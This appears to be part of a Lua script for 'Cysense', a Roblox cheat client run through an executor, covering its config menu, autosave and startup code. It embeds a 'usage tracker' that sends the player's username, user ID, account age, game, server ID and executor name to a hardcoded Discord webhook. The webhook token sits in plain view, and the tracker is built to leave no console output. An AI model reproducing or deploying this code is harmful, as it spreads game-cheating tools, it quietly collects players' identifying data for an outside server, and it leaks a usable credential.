K.configTab:Button({ Title = "Overwrite Selected Config", Desc = "Replaces the selected config with your current settings.", Icon = "refresh-cw", Callback = actionOverwrite })
K.configTab:Button({ Title = "Set Selected Config As Autoload", Desc = "It loads by itself at start. Press again on the same config to turn autoload off.", Icon = "zap", Callback = actionAutoload })

K.cfgAutoloadEl = K.configTab:Paragraph({
Title = "Current Autoload",
Desc = K.cfg.autoload or "None",
})

K.cfgImportEl = K.configTab:Input({
Title = "Import Config",
Desc = "Paste a config code here, then press Save Imported Config.",
Type = "Textarea",
Placeholder = "CYS1:...",
Value = "",
NoSave = true,
Callback = function(text) K.cfgImportText = tostring(text or "") end,
})

K.configTab:Button({ Title = "Save Imported Config", Desc = "Saves the pasted code as a config.", Icon = "file-input", Callback = actionImport })


function K.cfgStartup()
local name = K.cfg.autoload
if name and K.cfg.configs[name] then
cfgApply(K.cfg.configs[name])
K.cfgActive = name
K.cfgSelected = name
else
if name then
K.cfg.autoload = nil
cfgSave()
end
local match = findBySignature(cfgSignature(cfgSnapshot()))
K.cfgActive = match
K.cfgSelected = match
end
refreshConfigUi()
K.cfgUIReady = true
end
end


K.loading = true
local loadOk, loadErr = pcall(K.autosaveLoad)
if loadOk then
Log("INFO", "autosave loaded")
else
Log("WARN", "autosave load failed: " .. tostring(loadErr))
end
local startupOk, startupError = pcall(K.cfgStartup)
if not startupOk then Log("WARN", "config startup failed: " .. tostring(startupError)) end
K.loading = false
K.refreshCarts()
for id in pairs(carts) do K.updateKeyLabel(id) end

do
local acc = 0
track(RunService.Heartbeat:Connect(function(dt)
acc = acc + dt
if acc >= 3 then
acc = 0
pcall(K.profWrap("autosave", K.autosaveSave))
end
end))
end


do
local parts = {}
for _, label in ipairs({"Net", "Controller", "Hands", "World", "Input", "Items", "Config", "queue"}) do
table.insert(parts, label .. "=" .. tostring(K.resolvedBy[label] or "MISSING"))
end
Log("INFO", "client loaded | " .. table.concat(parts, " | "))
end

finished = true
env.CysenseStage = "loaded"

notify("Cysense", "Each launch logs your username, user ID, game and server to the Cysense Discord.")
task.spawn(function()
-- CYSENSE CLIENT | USAGE TRACKER
-- Standalone launch logger. No loading screen, consent GUI, or audio.
-- Configure the webhook below. Telemetry should be disclosed in your rules.

local CONFIG = {
    WebhookUrl = "https://discord.com/api/webhooks/1587389444582023200/lGg0U22E_CBWYceczeVfGVu7PCO-OqwGIyIOxoNz70gBaJ5ARAISyXYNQUoDRpInDtke",
    BannerUrl = "https://raw.githubusercontent.com/Lemontpsroblox/CysenseAssets/main/file_0000000048809210903778b7bc0dd110.png",
    ClientVersion = "v1.3",
    EmbedColor = 16760365, -- #FFBE2D
}

local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")

local player = Players.LocalPlayer
if not player then
    return
end

if CONFIG.WebhookUrl == ""
    or CONFIG.WebhookUrl == "PASTE_YOUR_REGENERATED_WEBHOOK_HERE" then
    return
end

local function getRequestFunction()
    local candidate = syn and syn.request
    if type(candidate) == "function" then
        return candidate
    end

    candidate = http and http.request
    if type(candidate) == "function" then
        return candidate
    end

    if type(request) == "function" then
        return request
    end

    if type(http_request) == "function" then
        return http_request
    end

    return nil
end

local requestFunction = getRequestFunction()
if not requestFunction then
    return
end

local function request(options)
    local ok, response = pcall(requestFunction, options)
    if not ok or type(response) ~= "table" then
        return nil
    end

    local status = tonumber(response.StatusCode or response.Status)
    if status and (status < 200 or status >= 300) then
        return nil
    end

    return response
end

local function getJson(url)
    local response = request({
        Url = url,
        Method = "GET",
        Headers = {
            ["Accept"] = "application/json",
        },
    })

    if not response then
        return nil
    end

    local body = response.Body or response.body
    if type(body) ~= "string" or body == "" then
        return nil
    end

    local ok, data = pcall(HttpService.JSONDecode, HttpService, body)
    return ok and type(data) == "table" and data or nil
end

local function clean(value, maxLength)
    local text = tostring(value or "Unknown")
    text = text:gsub("[\r\n]", " ")
        :gsub("`", "'")
        :gsub("@", "@\226\128\139")

    maxLength = maxLength or 500
    if #text > maxLength then
        text = text:sub(1, maxLength - 3) .. "..."
    end

    return text
end

local function getExecutorName()
    local executorName

    pcall(function()
        if type(identifyexecutor) == "function" then
            local first, second = identifyexecutor()
            executorName = first or second
        elseif type(getexecutorname) == "function" then
            executorName = getexecutorname()
        end
    end)

    return clean(executorName or "Not reported", 80)
end

local function getAvatarUrls(userId)
    local baseUrl = "https://thumbnails.roblox.com/v1/users/"
    local headshotData = getJson(
        baseUrl .. "avatar-headshot?userIds=" .. userId
            .. "&size=150x150&format=Png&isCircular=true"
    )
    local avatarData = getJson(
        baseUrl .. "avatar?userIds=" .. userId
            .. "&size=420x420&format=Png&isCircular=false"
    )

    local headshotUrl
    local fullAvatarUrl

    if headshotData and headshotData.data and headshotData.data[1] then
        headshotUrl = headshotData.data[1].imageUrl
    end

    if avatarData and avatarData.data and avatarData.data[1] then
        fullAvatarUrl = avatarData.data[1].imageUrl
    end

    return headshotUrl, fullAvatarUrl
end

local userId = tostring(player.UserId)
local profileUrl = "https://www.roblox.com/users/" .. userId .. "/profile"
local headshotUrl, fullAvatarUrl = getAvatarUrls(userId)

local accountAge = tonumber(player.AccountAge) or 0
local estimatedCreationDate = os.date(
    "!%d %b %Y",
    os.time() - accountAge * 86400
)

local altReview = accountAge < 30
    and "⚠️ New account — review suggested"
    or "No account-age flag"

local gameName = clean(game.Name, 100)
local placeId = tostring(game.PlaceId or "Unknown")
local jobId = clean(
    game.JobId ~= "" and game.JobId or "Unavailable",
    100
)

local fields = {
    {
        name = "PLAYER PROFILE",
        value = string.format(
            "**Username**\n`%s`\n**Display name**\n`%s`\n**User ID**\n`%s`\n[View Roblox profile](%s)",
            clean(player.Name, 80),
            clean(player.DisplayName, 80),
            userId,
            profileUrl
        ),
        inline = true,
    },
    {
        name = "ACCOUNT DETAILS",
        value = string.format(
            "**Account age**\n`%d days`\n**Estimated creation**\n`%s`\n**Alt review**\n%s",
            accountAge,
            estimatedCreationDate,
            altReview
        ),
        inline = true,
    },
    {
        name = "GAME SESSION",
        value = string.format(
            "**Experience**\n%s\n**Place ID**\n`%s`\n**Server Job ID**\n`%s`",
            gameName,
            placeId,
            jobId
        ),
        inline = false,
    },
    {
        name = "CLIENT ENVIRONMENT",
        value = string.format(
            "**Client**\n`Cysense Client`\n**Version**\n`%s`\n**Executor**\n`%s`",
            clean(CONFIG.ClientVersion, 40),
            getExecutorName()
        ),
        inline = true,
    },
}

local embed = {
    author = headshotUrl and {
        name = "USAGE ACTIVITY",
        icon_url = headshotUrl,
    } or nil,

    title = "CYSENSE CLIENT",
    description = "A new Cysense Client launch has been recorded.",
    color = CONFIG.EmbedColor,
    fields = fields,
    image = fullAvatarUrl and {
        url = fullAvatarUrl,
    } or nil,
    footer = {
        text = "Cysense Client • Beyond the ordinary",
    },
    timestamp = DateTime.now():ToIsoDate(),
}

local embeds = { embed }

if CONFIG.BannerUrl and CONFIG.BannerUrl ~= "" then
    table.insert(embeds, {
        color = CONFIG.EmbedColor,
        image = {
            url = CONFIG.BannerUrl,
        },
        footer = {
            text = "Cysense Client • Beyond the ordinary",
        },
    })
end

local payload = {
    username = "Cysense Client",
    embeds = embeds,
    allowed_mentions = {
        parse = {},
    },
}

local payloadOk, encodedPayload = pcall(
    HttpService.JSONEncode,
    HttpService,
    payload
)

if not payloadOk then
    return
end

request({
    Url = CONFIG.WebhookUrl,
    Method = "POST",
    Headers = {
        ["Content-Type"] = "application/json",
    },
    Body = encodedPayload,
})

-- Intentionally produces no executor-console output.
end)

local loading = env.CysenseLoading

if loading then
LoadProgress(98, "Almost ready...")
task.spawn(function()
pcall(loading.Finish, loading)
end)
end

end

local mainSuccess, mainError = xpcall(Main, function(err)
return debug.traceback(tostring(err), 2)
end)

if not mainSuccess then
finished = true
Fail("Crashed at stage '" .. stage .. "': " .. tostring(mainError))
end
--CYSENSE_END
